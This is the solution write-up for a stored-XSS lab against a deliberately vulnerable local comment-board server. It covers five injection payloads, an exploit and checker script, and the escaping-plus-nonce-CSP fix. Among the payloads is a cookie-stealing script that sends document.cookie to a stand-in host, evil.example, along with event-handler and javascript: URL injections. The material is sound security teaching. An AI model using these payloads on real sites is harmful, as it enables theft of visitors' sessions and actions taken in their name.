# Solution — Lab 08.1 Stored XSS in a comment board

> **Spoiler warning.** This is the complete answer. Try the hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 35–50 min · **Where to run it:** any Linux/macOS shell with Python 3 (stdlib only) and `curl`. No real browser.
> All commands are run from the lab directory unless stated otherwise:
> `modules/08-client-side/labs/stored-xss-comments`
>
> A real browser isn't needed: `exploit/html_exec_check.py` tokenises the rendered page the way a browser would, finds script-execution sinks containing your marker, and applies the page's CSP to decide whether each would actually run.

---

## 1. The bug in one paragraph

`vulnerable/server.py` `render()` (lines 24–29) pastes stored `author` and `text` into HTML with f-strings and **no encoding**, across two output contexts: the `author` goes into a double-quoted attribute (`title="{author}"`) *and* element content, and `text` goes into element content (`<p class="text">{text}</p>`). Comments are stored and shown to every visitor, so an attacker who posts `<script>...</script>` (element context) or `" onmouseover="..."` (attribute breakout) gets JavaScript running in **every visitor's** browser, in the site's origin. There's also no Content-Security-Policy, so nothing stops inline scripts or event handlers from executing.

## 2. Background you need

Read [Module 08 README, §2 Reflected and stored XSS](../../README.md#2-reflected-and-stored-xss), §3 Output contexts, and §6 CSP.

The mechanism: the browser's HTML parser turns bytes into a tree. If attacker bytes contain `<` or `"` in the right place, the parser reads them as *markup* (a new tag, the end of an attribute) rather than as *text*. Encoding at output time turns those bytes into harmless character references so the parser keeps them as text.

Each context has different "dangerous" characters:
```
 element content:            <p>…HERE…</p>          danger: <   (starts a tag)
 double-quoted attribute:    title="…HERE…"         danger: "   (ends the attribute)
 URL attribute:              href="…HERE…"           danger: javascript:  (a scheme, no < or " needed)
```

**Stored vs reflected:** stored XSS lives in the database and fires for everyone who views the page (including admins), without any per-victim link. The classic proof is `alert(document.domain)`; real payloads steal cookies or call internal APIs as the victim.

## 3. Step-by-step walkthrough

### Step 1 — Start the board, post a benign comment

```bash
# dir: modules/08-client-side/labs/stored-xss-comments
python3 vulnerable/server.py 19081 &
echo $!
curl -s -X POST localhost:19081/comment --data-urlencode 'author=bob' --data-urlencode 'text=<b>hi</b>' -o /dev/null -w "post=%{http_code}\n"
curl -s localhost:19081/ | grep -A1 bob
```
Real output:
```
post=303
<li><span class="author" title="bob">bob</span><p class="text"><b>hi</b></p></li>
</ul>
```
**What it means:** `<b>hi</b>` was stored raw and rendered raw — it would show as **bold**, not as the text `<b>hi</b>`. The server interprets user markup. That's the door.

### Step 2 — Element-context payload: a `<script>`

```bash
curl -s -X POST localhost:19081/comment --data-urlencode 'author=eve' \
  --data-urlencode "text=<script>fetch('//evil.example/c?'+document.cookie)</script>" -o /dev/null
curl -s localhost:19081/ | grep -i script | head -1
```
Real output:
```
<li><span class="author" title="eve">eve</span><p class="text"><script>fetch('//evil.example/c?'+document.cookie)</script></p></li>
```
**What it means:** the `<script>` is now a real element in the page. Every visitor's browser would run it and POST their cookie to `evil.example` (unless cookies are `HttpOnly` — but the attacker can also just call site APIs as the victim).

### Step 3 — Attribute-context payload: break out of `title="..."`

The `author` is placed inside `title="{author}"`. Inject a `"` to close the attribute and add your own:
```bash
curl -s -X POST localhost:19081/comment --data-urlencode 'author=" onmouseover="alert(1)" x="' --data-urlencode 'text=hi' -o /dev/null
curl -s localhost:19081/ | grep onmouseover
```
Real output:
```
<li><span class="author" title="" onmouseover="alert(1)" x="">" onmouseover="alert(1)" x="</span><p class="text">hi</p></li>
```
**What it means:** read the tag: `title=""` (closed early), then a brand-new `onmouseover="alert(1)"` attribute the attacker added, then `x=""` to swallow the trailing quote. Hovering the author name runs the handler. A more aggressive variant, `"><svg onload=alert(1)>`, closes the whole tag and starts a new element.

### Step 4 — Run the exploit (all five payloads + verdict)

```bash
python3 exploit/exploit.py 19081; echo "exit code: $?"
```
Real output:
```
[*] CSP: None
[*] payload text visible but HTML-escaped: False
[+] inline-script   /*XSSe47eb50a*/fetch('//evil.example/c?'+document.cookie) executes=True (no CSP)
[+] event-handler   <img onerror=...>                             executes=True (no CSP)
[+] event-handler   <span onmouseover=...>                        executes=True (no CSP)
[+] event-handler   <svg onload=...>                              executes=True (no CSP)
[+] event-handler   <svg onload=...>                              executes=True (no CSP)
[+] javascript-url  <a href=javascript:...>                       executes=True (no CSP)
EXPLOIT SUCCEEDED: an injected payload would run in every visitor's browser
exit code: 0
```
**What it means:** the checker found six executable sinks across the element, attribute and URL contexts. `CSP: None` and `executes=True (no CSP)` — with no policy, the browser runs all of them. Then stop the server:
```bash
kill %1
```

## 4. The exploit, explained

```python
m = "XSS" + secrets.token_hex(4)          # unique marker so we only flag OUR injections
payloads = [
    ("eve", f"<script>/*{m}*/fetch('//evil.example/c?'+document.cookie)</script>"),  # element ctx
    ("eve", f"<img src=x onerror=\"alert('{m}')\">"),                                # element ctx, handler
    (f"\" onmouseover=\"alert('{m}')\" x=\"", "hi"),                                  # attribute breakout
    (f"\"><svg onload=alert('{m}')>", "hi"),                                          # attribute → element
    ("eve", f"<a href=\"javascript:alert('{m}')\">click</a>"),                        # URL ctx
]
for author, text in payloads:
    post(port, author, text)
html_text, csp = page(port)
results, escaped = analyse(html_text, m, csp)
```
One payload per context/technique, each tagged with a random marker `m` so the checker counts only the injected sinks, not the page's own scripts.

The verdict comes from `html_exec_check.analyse`, which:
1. tokenises the page and records sinks whose value contains `m`: `<script>` bodies (`inline-script`), `on*` handlers (`event-handler`), `javascript:` URLs, `srcdoc`;
2. runs `csp_allows()` on each, approximating CSP3: a `<script>` needs a matching nonce or `'unsafe-inline'` with no nonce/hash in the policy; event handlers and `javascript:` URLs can never carry a nonce, so they need `'unsafe-inline'`, or `'unsafe-hashes'` plus a hash of that exact handler.

```python
if any(r["executes"] for r in results):
    print("EXPLOIT SUCCEEDED: ...")
```
Success = at least one injected sink would actually execute in a browser, policy included. That's stricter and more honest than "the payload appears in the HTML".

The `--legit` mode posts `I <3 tags like <b>bold</b> & "quotes"` and requires it to appear **escaped** (`I &lt;3 tags like &lt;b&gt;...&quot;quotes&quot;`), so a fix must still *display* such text correctly, not reject or mangle it.

## 5. The fix, explained

Key diff (`diff -u vulnerable/server.py patched/server.py`, trimmed):

```diff
+import base64, html, os
 ...
+e = lambda s: html.escape(s, quote=True)   # encodes & < > " '
 ...
-def render():
+def render(nonce):
     items = "\n".join(
-        f'<li><span class="author" title="{c["author"]}">{c["author"]}</span>'
-        f'<p class="text">{c["text"]}</p></li>'
+        f'<li><span class="author" title="{e(c["author"])}">{e(c["author"])}</span>'
+        f'<p class="text">{e(c["text"])}</p></li>'
         for c in COMMENTS
     )
     return f"""...<title>Board</title>
+<script nonce="{nonce}">/* first-party app script */</script></head>
 ..."""
 ...
-        body = render().encode()
+        nonce = base64.b64encode(os.urandom(18)).decode()
+        body = render(nonce).encode()
         ...
+        self.send_header("Content-Security-Policy",
+                         f"script-src 'nonce-{nonce}' 'strict-dynamic'; object-src 'none'; base-uri 'none'")
+        self.send_header("X-Content-Type-Options", "nosniff")
```

| Change | Why it closes the hole |
|---|---|
| **`html.escape(s, quote=True)` at render time** (primary fix) | Turns `<`→`&lt;`, `>`→`&gt;`, `"`→`&quot;`, `&`→`&amp;`, `'`→`&#x27;`. The HTML tokenizer then emits them as *character data* in the text node / attribute value — they can't start a tag or end an attribute. Correct for both contexts here (HTML text and *quoted* attribute). |
| **Encode on output, store raw** | The DB keeps exactly what the user typed; each output context applies its own encoding. This is why `<3` and `"quotes"` still display correctly. |
| **Per-response nonce CSP** `script-src 'nonce-...' 'strict-dynamic'` (defence in depth) | If some future template forgets to encode, injected inline `<script>` without the nonce won't run, and inline event handlers / `javascript:` URLs never run under a nonce policy. `object-src 'none'`, `base-uri 'none'` close common bypasses. |
| **`X-Content-Type-Options: nosniff`** | Stops the browser from re-interpreting the response as a different content type. |

**Proof the escaping works:**
```bash
python3 patched/server.py 19081 &
curl -s -X POST localhost:19081/comment --data-urlencode 'author=eve' --data-urlencode "text=<script>alert(1)</script>" -o /dev/null
curl -s localhost:19081/ | grep eve
curl -s -X POST localhost:19081/comment --data-urlencode 'author=" onmouseover="alert(1)" x="' --data-urlencode 'text=hi' -o /dev/null
curl -s localhost:19081/ | grep 'onmouseover="'   # prints nothing: no live attribute
kill %1
```
```
<li><span class="author" title="eve">eve</span><p class="text">&lt;script&gt;alert(1)&lt;/script&gt;</p></li>
```
The `<script>` is now the literal text `&lt;script&gt;...`, and the attribute breakout produced `title="&quot; onmouseover=&quot;..."` (one attribute, all quotes encoded), so `grep 'onmouseover="'` finds no handler. (A plain `grep onmouseover` still prints the line, because the word is there as harmless text; what's gone is the *attribute*.)

**Proof the CSP alone would block even unescaped payloads** (LAB.md Step 4), using the checker directly:
```bash
python3 -I - "$PWD" <<'EOF'
import sys; sys.path.insert(0, sys.argv[1]+"/exploit")
from html_exec_check import analyse
m="XSSmark"
html=f'<script>/*{m}*/alert(1)</script><img src=x onerror="alert(\'{m}\')">'
csp="script-src 'nonce-abc123' 'strict-dynamic'; object-src 'none'; base-uri 'none'"
for r,_ in [analyse(html,m,csp)]:
    for s in r: print(s["kind"], "executes=", s["executes"], "|", s["why"])
EOF
```
```
inline-script executes= False | blocked by nonce/hash policy
event-handler executes= False | inline handlers blocked by CSP
```
Same HTML with `csp=None` gives `executes=True` for both — that's the independent second barrier.

**What it still does NOT cover:**
- **Other contexts.** A user URL rendered as a real `href="{url}"` needs a **scheme allowlist** (`http`/`https`/`mailto`) — `html.escape` won't stop `javascript:` (it contains no `<` or `"`). Data inside `<script>` needs JSON encoding plus escaping `<`. CSS contexts need CSS escaping.
- **DOM XSS.** Client-side sinks like `innerHTML`/`document.write` aren't helped by server-side encoding; see the chapter on Trusted Types.
- **A stolen/guessed nonce** or a `'unsafe-inline'` policy would re-open inline execution; keep the nonce per-response and random.

## 6. Verify

```bash
# dir: modules/08-client-side/labs/stored-xss-comments   (stop any server on 19081 first)
bash test.sh; echo "exit code: $?"
```
Real output (trimmed):
```
== exploit vs vulnerable ==
[*] CSP: None
[*] payload text visible but HTML-escaped: False
[+] inline-script   ...fetch('//evil.example/c?'+document.cookie) executes=True (no CSP)
[+] event-handler   <img onerror=...>   executes=True (no CSP)
...
EXPLOIT SUCCEEDED: an injected payload would run in every visitor's browser
== exploit vs patched ==
[*] CSP: "script-src 'nonce-...' 'strict-dynamic'; object-src 'none'; base-uri 'none'"
[*] payload text visible but HTML-escaped: True
EXPLOIT FAILED: no executable injected sink
== functional check vs patched ==
comment rendered as text: True
PASS: exploit succeeds on vulnerable, fails on patched
exit code: 0
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Your shell eats the `<`, `"`, `&` in the payload | Unquoted/unescaped curl data | Use `--data-urlencode 'text=...'` and single-quote the value |
| Posting returns nothing | It's a 303 redirect to `/` | Use `-o /dev/null -w "%{http_code}"`; then `curl /` to see the stored comment |
| Patched page shows `&lt;b&gt;` literally and you think it's broken | That's correct: markup is now shown as text | Only actual tags you *intend* (there are none from users) should render |
| Your fix escapes element content but attribute breakout still works | You used `html.escape(s)` without `quote=True`, so `"` isn't encoded | Use `quote=True` (encodes `"` and `'`) |
| You added a CSP with `'unsafe-inline'` and the exploit still passes | `'unsafe-inline'` re-enables inline scripts/handlers | Use a per-response `'nonce-...'`; don't add `'unsafe-inline'` |
| `javascript:` link still runs after escaping | `html.escape` doesn't neutralise URL schemes | For real `href`s, allowlist schemes (`http`/`https`/`mailto`) |
| `Address already in use` | Old server still on 19081 | `kill %1` or `pkill -f "server.py 19081"` |

## 8. Check your understanding

1. Why does the same value need different handling in `title="{author}"` versus `<p>{text}</p>`?
   <details><summary>Answer</summary>Different output contexts have different terminators. In a quoted attribute, <code>"</code> ends it; in element content, <code>&lt;</code> starts a tag. <code>html.escape(s, quote=True)</code> covers both here, but a URL or script context would need different encoding entirely.</details>

2. Why is "the payload appears in the page source" not the same as "the payload executes"?
   <details><summary>Answer</summary>A browser only runs code in execution sinks (script bodies, event handlers, <code>javascript:</code> URLs), and a CSP can block those even when the markup is present. The checker models both the parse and the CSP, so it reports actual execution.</details>

3. After escaping, why can a visitor still see the literal text `<script>alert(1)</script>` without it running?
   <details><summary>Answer</summary>Escaping turns it into <code>&lt;script&gt;alert(1)&lt;/script&gt;</code>, which the tokenizer treats as character data in a text node. It is displayed as text; it never becomes a <code>&lt;script&gt;</code> element.</details>

4. The patch adds a nonce CSP. Why is that valuable even though the escaping already fixes the bug?
   <details><summary>Answer</summary>Defence in depth: if any future template or code path forgets to encode, injected inline scripts (no matching nonce) and all inline event handlers are still refused by the browser.</details>

5. A new "website" field is rendered as `<a href="{url}">`. Does `html.escape(url, quote=True)` make it safe? Why or why not?
   <details><summary>Answer</summary>No. <code>javascript:alert(1)</code> contains none of the characters <code>html.escape</code> encodes, so it survives and runs on click. URL contexts need a scheme allowlist (<code>http</code>/<code>https</code>/<code>mailto</code>), not just HTML-entity encoding.</details>
